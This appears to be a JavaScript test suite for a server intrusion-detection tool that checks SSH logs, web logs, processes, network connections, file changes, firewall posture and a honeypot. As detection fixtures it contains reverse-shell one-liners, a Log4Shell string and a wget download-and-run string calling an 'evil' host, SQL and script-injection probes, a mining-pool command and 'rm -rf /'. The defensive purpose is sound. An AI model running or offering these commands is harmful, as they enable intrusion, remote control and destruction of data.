import { test } from 'node:test'
import assert from 'node:assert/strict'
import { createHash } from 'node:crypto'
import {
  parseAuthLine, AuthMonitor, parseAccessLine, classifyRequest, WebMonitor, scanProcess, CpuWatch, parseListeners, parseConnections,
  newListeners, scanConnections, diffFiles, classifyPath, describeAccounts, describeKeys, ufwOpenPorts, portIsOpen, postureChecks,
  scanHoneypot,
} from '../deploy/sentinel/lib.mjs'

const sha = (text) => createHash('sha256').update(text).digest('hex')
const T = '2026-10-29T08:16:22.205126+01:00 vps '
const clock = () => Date.parse('2026-10-29T08:30:00+01:00')
const ids = (list) => list.map((item) => item.kind)

test('auth lines from the real server are understood', () => {
  const accepted = parseAuthLine(`${T}sshd[156928]: Accepted publickey for root from 153.67.85.164 port 63018 ssh2: ED25519 SHA256:n7i9NfrNFiAbc`)
  assert.deepEqual({ ...accepted, at: undefined }, { type: 'accepted', method: 'publickey', user: 'root', ip: '153.67.85.164', keyType: 'ED25519', fp: 'SHA256:n7i9NfrNFiAbc', at: undefined })
  assert.equal(accepted.at, Date.parse('2026-10-29T08:16:22.205+01:00'))
  assert.equal(parseAuthLine(`${T}sshd[1]: Invalid user admin from 2.57.122.76 port 51110`).type, 'failure')
  assert.equal(parseAuthLine(`${T}sshd[1]: Connection closed by authenticating user root 2.57.122.76 port 51112 [preauth]`).user, 'root')
  assert.equal(parseAuthLine(`${T}sshd[1]: Failed password for root from 1.2.3.4 port 22 ssh2`).how, 'failed-password')
  assert.equal(parseAuthLine(`${T}sshd[1]: Failed password for invalid user bob from 1.2.3.4 port 22 ssh2`), null, 'an invalid user is already counted by its “Invalid user” line')
  assert.equal(parseAuthLine(`${T}sshd[1]: Connection closed by invalid user admin 2.57.122.76 port 5 [preauth]`), null, 'the second line of the same attempt is not counted twice')
  assert.equal(parseAuthLine(`${T}CRON[1]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)`), null)
  assert.equal(parseAuthLine(`${T}useradd[99]: new user: name=backdoor, UID=1002, GID=1002, home=/home/backdoor, shell=/bin/bash`).type, 'new-user')
  assert.equal(parseAuthLine(`${T}usermod[99]: add 'backdoor' to group 'sudo'`).group, 'sudo')
  assert.equal(parseAuthLine(`${T}sudo:   deplay : PWD=/opt/deplay ; USER=root ; COMMAND=/opt/deplay/deploy/service-route.sh x`).type, 'sudo-run')
})

test('SSH guessing is aggregated per address and day, with deltas', () => {
  const monitor = new AuthMonitor({ now: clock })
  for (let i = 0; i < 30; i++) monitor.feed(`${T}sshd[1]: Invalid user u${i} from 2.57.122.76 port ${i}`)
  for (let i = 0; i < 5; i++) monitor.feed(`${T}sshd[1]: Invalid user x from 9.9.9.9 port ${i}`)
  const first = monitor.flush()
  assert.equal(first.length, 1, 'below 20 attempts per day: nothing')
  assert.equal(first[0].kind, 'ssh.bruteforce')
  assert.equal(first[0].subject, '2.57.122.76')
  assert.equal(first[0].count, 30)
  assert.equal(first[0].severity, 'low')
  assert.equal(monitor.flush().length, 0, 'nothing new, nothing reported')
  for (let i = 0; i < 12; i++) monitor.feed(`${T}sshd[1]: Connection closed by authenticating user root 2.57.122.76 port ${i} [preauth]`)
  const second = monitor.flush()
  assert.equal(second[0].count, 12, 'the next report carries only the new attempts')
  assert.equal(second[0].fingerprint, first[0].fingerprint, 'same fact, same fingerprint')
  assert.ok(second[0].detail.includes('real accounts: root'))
})

test('successful logins: new address, new key, password, after guessing', () => {
  const monitor = new AuthMonitor({ now: clock, knownIps: ['1.1.1.1'], knownKeys: ['SHA256:known'] })
  assert.deepEqual(monitor.feed(`${T}sshd[1]: Accepted publickey for root from 1.1.1.1 port 1 ssh2: ED25519 SHA256:known`), [])
  const newIp = monitor.feed(`${T}sshd[1]: Accepted publickey for root from 5.5.5.5 port 1 ssh2: ED25519 SHA256:known`)
  assert.deepEqual(ids(newIp), ['ssh.login.new-ip'])
  assert.equal(newIp[0].severity, 'medium')
  assert.deepEqual(monitor.feed(`${T}sshd[1]: Accepted publickey for root from 5.5.5.5 port 2 ssh2: ED25519 SHA256:known`), [], 'learned: reported once')
  const newKey = monitor.feed(`${T}sshd[1]: Accepted publickey for root from 1.1.1.1 port 3 ssh2: ED25519 SHA256:other`)
  assert.deepEqual(ids(newKey), ['ssh.login.new-key'])
  assert.equal(newKey[0].severity, 'high')
  const password = monitor.feed(`${T}sshd[1]: Accepted password for ubuntu from 1.1.1.1 port 4 ssh2`)
  assert.ok(ids(password).includes('ssh.login.password'))
  for (let i = 0; i < 15; i++) monitor.feed(`${T}sshd[1]: Invalid user a from 6.6.6.6 port ${i}`)
  const breach = monitor.feed(`${T}sshd[1]: Accepted publickey for ubuntu from 6.6.6.6 port 9 ssh2: ED25519 SHA256:known`)
  assert.ok(ids(breach).includes('ssh.login.after-bruteforce'))
  assert.equal(breach.find((item) => item.kind === 'ssh.login.after-bruteforce').severity, 'critical')
})

test('learning mode records history without alerts', () => {
  const monitor = new AuthMonitor({ now: clock, learning: true })
  assert.deepEqual(monitor.feed(`${T}sshd[1]: Accepted publickey for root from 7.7.7.7 port 1 ssh2: ED25519 SHA256:abc`), [])
  assert.deepEqual(monitor.feed(`${T}useradd[99]: new user: name=old, UID=1`), [])
  monitor.learning = false
  assert.deepEqual(monitor.feed(`${T}sshd[1]: Accepted publickey for root from 7.7.7.7 port 2 ssh2: ED25519 SHA256:abc`), [])
  assert.deepEqual(monitor.state().knownIps, ['7.7.7.7'])
})

test('account creation, privilege changes, sudo', () => {
  const monitor = new AuthMonitor({ now: clock })
  assert.equal(monitor.feed(`${T}useradd[99]: new user: name=backdoor, UID=1002, GID=1002`)[0].severity, 'high')
  assert.equal(monitor.feed(`${T}usermod[99]: add 'backdoor' to group 'sudo'`)[0].kind, 'user.privilege')
  assert.deepEqual(monitor.feed(`${T}usermod[99]: add 'bob' to group 'video'`), [], 'harmless groups are ignored')
  assert.equal(monitor.feed(`${T}sudo:  mallory : user NOT in sudoers ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/bash`)[0].kind, 'sudo.failure')
  assert.deepEqual(monitor.feed(`${T}sudo:   deplay : PWD=/opt/deplay ; USER=root ; COMMAND=/opt/deplay/deploy/domain-route.sh`), [], 'the application user is expected')
  assert.equal(monitor.feed(`${T}sudo:   mallory : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/bash`)[0].kind, 'sudo.unexpected-user')
})

const line = (ip, path, status = 404, extra = {}) => `${ip} - - [29/Oct/2026:08:08:23 +0100] "${extra.method ?? 'GET'} ${path} HTTP/1.1" ${status} ${extra.bytes ?? 548} "-" "${extra.ua ?? 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/140'}"`

test('access log lines', () => {
  const rec = parseAccessLine(line('87.251.64.127', '/index.html?x=1', 403))
  assert.equal(rec.ip, '87.251.64.127')
  assert.equal(rec.status, 403)
  assert.equal(rec.path, '/index.html?x=1')
  assert.equal(rec.at, Date.UTC(2026, 9, 29, 7, 8, 23))
  const binary = parseAccessLine('87.251.64.127 - - [29/Oct/2026:08:08:23 +0100] "\\x16\\x03\\x01\\x02\\x00" 400 150 "-" "-"')
  assert.equal(binary.method, '')
  assert.equal(parseAccessLine('not a log line'), null)
})

test('requests are classified', () => {
  const c = (path, ua) => classifyRequest(parseAccessLine(line('1.2.3.4', path, 404, { ua })))
  assert.ok(c('/.env').probe && c('/.env').sensitive)
  assert.ok(c('/.git/config').sensitive)
  assert.ok(c('/wp-login.php').probe)
  assert.ok(c('/phpmyadmin/index.php').probe)
  assert.equal(c('/index.html').probe, null)
  assert.equal(c('/api/projects').probe, null)
  assert.equal(c('/.well-known/acme-challenge/token').probe, null, 'certificate issuance is not a probe')
  assert.equal(c('/search?q=hello').exploit, null)
  assert.equal(c('/a?id=1%20union%20select%20password%20from%20users').exploit, 'SQL injection')
  assert.equal(c('/a?q=<script>alert(1)</script>').exploit, 'script injection')
  assert.equal(c('/?x=${jndi:ldap://evil/a}').exploit, 'Log4Shell')
  assert.equal(c('/../../../../etc/passwd').exploit, 'path traversal')
  assert.equal(c('/cgi-bin/x?c=wget%20http://evil/x.sh').exploit, 'download and run')
  assert.equal(c('/', 'sqlmap/1.7').scanner, true)
  assert.equal(c('/', 'Mozilla/5.0 Chrome').scanner, false)
})

test('web monitor: probes, exploits, exposed files, floods, auth floods', () => {
  const monitor = new WebMonitor({ now: clock })
  const out = []
  for (const path of ['/.env', '/wp-login.php', '/.git/config', '/phpmyadmin/']) out.push(...monitor.feed(line('45.1.1.1', path), 'site-a.log'))
  assert.deepEqual(out, [])
  const flush = monitor.flush()
  assert.deepEqual(ids(flush), ['web.probe'])
  assert.equal(flush[0].count, 4)
  assert.equal(flush[0].severity, 'low')

  assert.deepEqual(monitor.feed(line('45.1.1.2', '/.env', 200, { bytes: 312 }), 'site-b.log'), [], 'decided at the next flush')
  const exposed = monitor.flush().filter((item) => item.kind === 'web.exposed-file')
  assert.equal(exposed.length, 1)
  assert.equal(exposed[0].severity, 'high')
  assert.equal(exposed[0].subject, '/.env')
  monitor.feed(line('45.1.1.2', '/.env', 200, { bytes: 312 }), 'site-b.log')
  assert.equal(monitor.flush().filter((item) => item.kind === 'web.exposed-file').length, 1, 'the same fingerprint again: the application counts it once more, no new alert')
  monitor.feed(line('45.1.1.3', '/.env', 200, { bytes: 0 }), 'site-c.log')
  assert.equal(monitor.flush().filter((item) => item.kind === 'web.exposed-file').length, 0, 'an empty answer is not an exposure')

  monitor.feed(line('45.1.1.4', '/a?x=1+union+select+1,2'), 'site-a.log')
  const attack = monitor.flush()
  assert.equal(attack.find((item) => item.kind === 'web.exploit').severity, 'medium')

  const flood = []
  for (let i = 0; i < 950; i++) flood.push(...monitor.feed(line('45.1.1.5', `/p${i}`, 200), 'site-a.log'))
  assert.deepEqual(ids(flood), ['web.flood'])

  const auth = []
  for (let i = 0; i < 31; i++) auth.push(...monitor.feed(line('45.1.1.6', '/api/login', 401, { method: 'POST' }), 'site-a.log'))
  assert.deepEqual(ids(auth), ['web.auth-flood'])
  // Une application monopage répond 200 à tout, même à /.env : même taille que l'accueil, ou même taille pour plusieurs chemins
  const spa = new WebMonitor({ now: clock })
  for (let i = 0; i < 3; i++) spa.feed(line('1.1.1.1', '/', 200, { bytes: 18427 }), 'spa.log')
  spa.feed(line('45.1.1.9', '/.env', 200, { bytes: 18427 }), 'spa.log')
  assert.equal(spa.flush().filter((item) => item.kind === 'web.exposed-file').length, 0)
  const catchAll = new WebMonitor({ now: clock })
  for (const path of ['/.env', '/backup/.env', '/old/.env', '/admin/.env']) catchAll.feed(line('45.1.1.7', path, 200, { bytes: 1447 }), 'catch.log')
  assert.equal(catchAll.flush().filter((item) => item.kind === 'web.exposed-file').length, 0, 'the same size for four paths is a catch-all page')
  const real = new WebMonitor({ now: clock })
  real.feed(line('45.1.1.9', '/.git/config', 200, { bytes: 94 }), 'spa.log')
  real.feed(line('45.1.1.9', '/wp-login.php', 404, { bytes: 548 }), 'spa.log')
  assert.equal(real.flush().filter((item) => item.kind === 'web.exposed-file')[0].subject, '/.git/config', 'a lone file with its own size is real')
  assert.deepEqual(new WebMonitor({ now: clock }).feed(line('45.1.1.8', '/?file=../../.env', 200, { bytes: 500 }), 'x.log'), [])
  assert.deepEqual(new WebMonitor({ now: clock, trusted: ['9.9.9.9'] }).feed(line('9.9.9.9', '/.env', 200), 'x'), [], 'trusted addresses are ignored')
})

test('processes: miners, reverse shells, temporary folders, web shells', () => {
  const p = (over) => ({ pid: 42, ppid: 1, uid: 0, comm: 'x', exe: '/usr/bin/x', cmdline: 'x', container: false, parentComm: 'systemd', ...over })
  assert.deepEqual(scanProcess(p({ comm: 'node', exe: '/opt/node22/bin/node', cmdline: 'node server.js' })), [])
  const miner = scanProcess(p({ comm: 'xmrig', exe: '/tmp/xmrig', cmdline: './xmrig -o stratum+tcp://pool.minexmr.com:4444 -u wallet' }))
  assert.equal(miner[0].kind, 'process.miner')
  assert.equal(miner[0].severity, 'critical')
  const containerMiner = scanProcess(p({ comm: 'node', exe: '/usr/local/bin/node', cmdline: 'node -e require("child_process").exec("./kdevtmpfsi")', container: true }))
  assert.equal(containerMiner[0].kind, 'process.miner')
  assert.ok(containerMiner[0].title.includes('user container'))
  assert.equal(scanProcess(p({ comm: 'bash', cmdline: 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1' }))[0].kind, 'process.reverse-shell')
  assert.equal(scanProcess(p({ comm: 'nc', cmdline: 'nc -e /bin/sh 1.2.3.4 9001' }))[0].kind, 'process.reverse-shell')
  assert.equal(scanProcess(p({ comm: 'python3', cmdline: `python3 -c import socket,subprocess;s=socket.socket();s.connect(("1.2.3.4",9));subprocess.call(["/bin/sh","-i"])` }))[0].kind, 'process.reverse-shell')
  assert.equal(scanProcess(p({ comm: 'kworkerds', exe: '/tmp/.x/kworkerds', cmdline: '/tmp/.x/kworkerds' })).find((f) => f.kind === 'process.tmp-exec').severity, 'high')
  assert.equal(scanProcess(p({ comm: 'a', exe: '/dev/shm/a (deleted)', cmdline: '/dev/shm/a' })).find((f) => f.kind === 'process.tmp-exec' || f.kind === 'process.deleted-exe').severity, 'high')
  assert.deepEqual(scanProcess(p({ comm: 'sshd', exe: '/usr/sbin/sshd (deleted)', cmdline: 'sshd' })), [], 'a package upgrade leaves the old binary deleted: not an alert')
  assert.deepEqual(scanProcess(p({ comm: 'esbuild', exe: '/tmp/esbuild', cmdline: 'esbuild --service', container: true })), [], 'build tools in containers may run from /tmp')
  assert.deepEqual(scanProcess(p({ comm: 'grep', exe: '/usr/bin/grep', cmdline: 'grep -r xmrig /var/log' })), [], 'looking for the word is not running a miner')
  assert.deepEqual(scanProcess(p({ comm: 'bash', exe: '/usr/bin/bash', cmdline: 'bash -c cp /bin/sleep /tmp/xmrig' })), [])
  assert.equal(scanProcess(p({ comm: 'bash', exe: '/usr/bin/bash', cmdline: 'bash -c ./x -o stratum+tcp://pool.minexmr.com:4444' }))[0].kind, 'process.miner', 'a pool address is a strong sign even inside a shell')
  assert.deepEqual(scanProcess(p({ comm: 'watchdogd', exe: '', cmdline: '[watchdogd]' })), [], 'kernel threads are not programs')
  assert.equal(scanProcess(p({ comm: 'sh', parentComm: 'nginx', cmdline: 'sh -c id' }))[0].kind, 'process.webshell')
  assert.deepEqual(scanProcess(p({ comm: 'sh', parentComm: 'node', cmdline: 'sh -c git clone' })), [])
  assert.deepEqual(scanProcess(p({ comm: 'code-server', exe: '/root/.local/lib/code-server/lib/node', cmdline: 'node' })), [], 'tools installed under ~/.local are normal')
})

test('sustained CPU', () => {
  const watch = new CpuWatch({ minutes: 3, containerMinutes: 5 })
  const hog = { pid: 7, comm: 'foo', cmdline: 'foo --run', cpu: 98, container: false }
  assert.deepEqual(watch.minute([hog]), [])
  assert.deepEqual(watch.minute([hog]), [])
  const third = watch.minute([hog])
  assert.equal(third[0].kind, 'process.cpu-hog')
  assert.deepEqual(watch.minute([hog]), [], 'reported once')
  assert.deepEqual(watch.minute([{ ...hog, cpu: 10 }]), [])
  assert.deepEqual(new CpuWatch({ minutes: 1 }).minute([{ ...hog, comm: 'mysqld' }]), [], 'allow-listed')
  const c = new CpuWatch({ minutes: 1, containerMinutes: 2 })
  const inBox = { ...hog, container: true }
  assert.deepEqual(c.minute([inBox]), [])
  assert.equal(c.minute([inBox]).length, 1)
})

test('network: listeners, mining pools, spam, scans', () => {
  const ss = `LISTEN 0 4096 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=1234,fd=3))
LISTEN 0 511 127.0.0.1:3100 0.0.0.0:* users:(("node",pid=99,fd=20))
LISTEN 0 80 0.0.0.0:3306 0.0.0.0:* users:(("mysqld",pid=500,fd=21))
LISTEN 0 128 [::]:4444 [::]:* users:(("nc",pid=777,fd=3))`
  const listeners = parseListeners(ss)
  assert.equal(listeners.length, 4)
  assert.deepEqual(listeners[0], { addr: '0.0.0.0', port: 22, proc: 'sshd', pid: 1234 })
  assert.equal(listeners[3].addr, '::')
  const known = new Set(['sshd:22', 'mysqld:3306'])
  const found = newListeners(listeners, known)
  assert.deepEqual(found.map((f) => f.subject), ['4444'], 'loopback and known listeners are ignored')
  assert.equal(found[0].severity, 'high', 'a netcat listener is never normal')
  assert.deepEqual(newListeners(listeners, known), [], 'learned')
  assert.deepEqual(newListeners([{ addr: '0.0.0.0', port: 9, proc: 'foo', pid: 1 }], new Set(), true), [], 'learning mode')
  assert.equal(newListeners([{ addr: '0.0.0.0', port: 6379, proc: 'redis', pid: 1 }], new Set())[0].severity, 'high')

  const conns = parseConnections(`0 0 10.0.0.5:44444 51.15.1.1:3333 users:(("kdevtmpfsi",pid=9,fd=4))
0 0 10.0.0.5:22 153.67.85.164:63018 users:(("sshd",pid=1,fd=4))
0 0 10.0.0.5:5000 192.168.1.9:3333 users:(("x",pid=2,fd=4))`)
  assert.equal(conns.length, 3)
  const miner = scanConnections(conns)
  assert.deepEqual(ids(miner), ['net.miner-connection'])
  assert.equal(miner[0].severity, 'critical')
  const inbound = parseConnections('0 0 10.0.0.5:22 39.105.146.165:45560 users:(("sshd",pid=1,fd=4))')
  assert.deepEqual(scanConnections(inbound, { listening: new Set([22]) }), [], 'an inbound client whose ephemeral port is a pool port is not a miner')
  assert.equal(scanConnections(inbound).length, 1, 'without the listening ports it would look outbound')
  const spam = scanConnections(Array.from({ length: 6 }, (_, i) => ({ local: 'a', remote: `8.8.8.${i}`, rport: 25, proc: 'php', pid: 1 })))
  assert.equal(spam[0].kind, 'net.spam')
  assert.deepEqual(scanConnections(Array.from({ length: 6 }, () => ({ local: 'a', remote: '8.8.8.8', rport: 25, proc: 'smtp', pid: 1 }))), [], 'the mail server is expected')
  const scan = scanConnections([], { synSent: Array.from({ length: 60 }, (_, i) => ({ local: 'a', remote: `9.9.${i}.1`, rport: 22, proc: 'masscan', pid: 3 })) })
  assert.equal(scan[0].kind, 'net.scan')
  const withState = parseConnections('ESTAB 0 0 10.0.0.5:1 51.15.1.1:4444 users:(("a",pid=1,fd=4))')
  assert.equal(withState[0].rport, 4444)
})

test('file integrity', () => {
  const before = { '/etc/passwd': sha('a'), '/etc/hosts': sha('h'), '/etc/cron.d/old': sha('c'), '/opt/x': sha('x') }
  const after = { '/etc/passwd': sha('b'), '/etc/hosts': sha('h'), '/etc/ld.so.preload': sha('/tmp/evil.so'), '/root/.ssh/authorized_keys': sha('k'), '/opt/x': sha('y') }
  const changes = diffFiles(before, after)
  const by = Object.fromEntries(changes.map((c) => [c.subject, c]))
  assert.equal(by['/etc/passwd'].severity, 'high')
  assert.equal(by['/etc/ld.so.preload'].severity, 'critical')
  assert.equal(by['/root/.ssh/authorized_keys'].severity, 'high')
  assert.equal(by['/etc/cron.d/old'].severity, 'low', 'a removed cron job is not an intrusion')
  assert.equal(by['/opt/x'].severity, 'low')
  assert.equal(by['/etc/hosts'], undefined)
  assert.equal(classifyPath('/etc/sudoers.d/90-cloud'), 'high')
  assert.equal(classifyPath('/etc/systemd/system/evil.service'), 'medium')
  assert.equal(classifyPath('/etc/ssh/sshd_config.d/50.conf'), 'high')
  assert.equal(diffFiles({ a: '1' }, { a: '1' }).length, 0)
})

test('what changed in accounts and keys is described', () => {
  assert.equal(describeAccounts('root:x:0:0\nubuntu:x:1000:1000', 'root:x:0:0\nubuntu:x:1000:1000\nbackdoor:x:0:0'), 'added: backdoor')
  assert.equal(describeAccounts('root:x:0:0\nbob:x:1', 'root:x:0:0\nbob:x:2'), 'modified: bob')
  assert.equal(describeAccounts('root:$6$a:1', 'root:$6$b:1', true), 'password or expiry changed: root')
  const key = (blob, comment) => `ssh-ed25519 ${blob} ${comment}`
  const out = describeKeys(key('AAAA1', 'me@laptop'), `${key('AAAA1', 'me@laptop')}\n${key('AAAA2', 'attacker@evil')}`, sha)
  assert.match(out, /keys added: ssh-ed25519 attacker@evil \[[0-9a-f]{12}\]/)
  assert.equal(describeKeys(key('AAAA1', 'a'), key('AAAA1', 'a'), sha), '')
})

test('firewall rules and the hardening report', () => {
  const rules = `-A ufw-user-input -p tcp --dport 22 -j ACCEPT
-A ufw-user-input -p tcp --dport 80 -j ACCEPT
-A ufw-user-input -p tcp -m multiport --dports 8433:8443 -j ACCEPT
-A ufw-user-input -p tcp -s 10.0.0.0/8 --dport 3306 -j ACCEPT`
  const open = ufwOpenPorts(rules)
  assert.equal(portIsOpen(open, 22), true)
  assert.equal(portIsOpen(open, 8440), true)
  assert.equal(portIsOpen(open, 3306), false, 'a rule limited to a source is not open to everyone')
  const checks = postureChecks({
    sshd: { passwordauthentication: 'no', permitrootlogin: 'without-password', maxauthtries: '6', x11forwarding: 'yes', permitemptypasswords: 'no' },
    ufwActive: true, ufwOpen: open,
    listeners: [{ addr: '0.0.0.0', port: 3306, proc: 'mysqld' }, { addr: '0.0.0.0', port: 6379, proc: 'docker-proxy' }, { addr: '127.0.0.1', port: 5432, proc: 'postgres' }],
    securityUpgrades: 91, rebootRequired: false, fail2ban: false, auditd: false, dockerGroup: ['ubuntu'], deployPerms: [],
  })
  const get = (id) => checks.find((c) => c.id === id)
  assert.equal(get('ssh-password').status, 'ok')
  assert.equal(get('ssh-root').status, 'info')
  assert.equal(get('firewall').status, 'ok')
  assert.equal(get('exposed-services').status, 'fail', 'redis behind docker-proxy bypasses ufw')
  assert.match(get('exposed-services').detail, /Redis/)
  assert.ok(!get('exposed-services').detail.includes('PostgreSQL'), 'loopback is fine')
  assert.match(get('exposed-services').detail, /MySQL .*\[blocked by the firewall\]|Redis/)
  assert.equal(get('updates').status, 'fail')
  assert.equal(get('docker-group').status, 'warn')
  assert.equal(get('intrusion-prevention').status, 'info')
  assert.equal(get('deploy-perms').status, 'ok')
  const bad = postureChecks({ sshd: { passwordauthentication: 'yes', permitrootlogin: 'yes' }, ufwActive: false, listeners: [{ addr: '0.0.0.0', port: 3306, proc: 'mysqld' }] })
  assert.equal(bad.find((c) => c.id === 'ssh-password').status, 'fail')
  assert.equal(bad.find((c) => c.id === 'ssh-root').status, 'fail')
  assert.equal(bad.find((c) => c.id === 'firewall').status, 'fail')
  assert.equal(bad.find((c) => c.id === 'exposed-services').status, 'fail')
})

test('honeypot SSH: a successful fake login, then each command, produces an updated critical finding', () => {
  const sessions = new Map()
  const connect = JSON.stringify({ event: 'connect', ip: '5.5.5.5', sessionId: 's1', port: 1 })
  const authFail = JSON.stringify({ event: 'auth', ip: '5.5.5.5', sessionId: 's1', user: 'root', password: 'a', tries: 1, accepted: false })
  const authOk = JSON.stringify({ event: 'auth', ip: '5.5.5.5', sessionId: 's1', user: 'root', password: 'toor', tries: 2, accepted: true })
  // La connexion et le premier échec de mot de passe ne produisent rien : trop de bruit pour pas assez de certitude.
  assert.deepEqual(scanHoneypot([connect, authFail], sessions), [])
  const afterLogin = scanHoneypot([authOk], sessions)
  assert.equal(afterLogin.length, 1)
  assert.equal(afterLogin[0].severity, 'critical')
  assert.equal(afterLogin[0].kind, 'honeypot.ssh')
  assert.match(afterLogin[0].detail, /toor/)
  assert.match(afterLogin[0].detail, /No command typed yet/)
  const cmd1 = JSON.stringify({ event: 'command', ip: '5.5.5.5', sessionId: 's1', user: 'root', index: 1, command: 'whoami' })
  const cmd2 = JSON.stringify({ event: 'command', ip: '5.5.5.5', sessionId: 's1', user: 'root', index: 2, command: 'rm -rf /' })
  const afterCommands = scanHoneypot([cmd1, cmd2], sessions)
  assert.equal(afterCommands.length, 2, 'one updated finding per command')
  assert.equal(afterCommands[0].fingerprint, afterLogin[0].fingerprint, 'same session, same empreinte: the app aggregates')
  assert.match(afterCommands[1].detail, /whoami.*rm -rf \//)
  const disconnect = JSON.stringify({ event: 'disconnect', ip: '5.5.5.5', sessionId: 's1', commands: 2 })
  assert.deepEqual(scanHoneypot([disconnect], sessions), [])
  assert.equal(sessions.size, 0, 'the session is forgotten once it ends')
  // Une ligne illisible, ou sans sessionId/ip, est ignorée plutôt que de faire planter la sentinelle
  assert.deepEqual(scanHoneypot(['not json', '{}', JSON.stringify({ event: 'command', ip: '1.1.1.1' })]), [])
})

test('honeypot SSH: a returning address is accepted on its very first try (tries stays 1, accepted says so)', () => {
  const sessions = new Map()
  const authFirstTry = JSON.stringify({ event: 'auth', ip: '6.6.6.6', sessionId: 's2', user: 'admin', password: 'hunter2', tries: 1, accepted: true })
  const found = scanHoneypot([authFirstTry], sessions)
  assert.equal(found.length, 1, 'accepted says so: no need for a second try to count this as a login')
  assert.equal(found[0].severity, 'critical')
  assert.match(found[0].detail, /hunter2/)
})
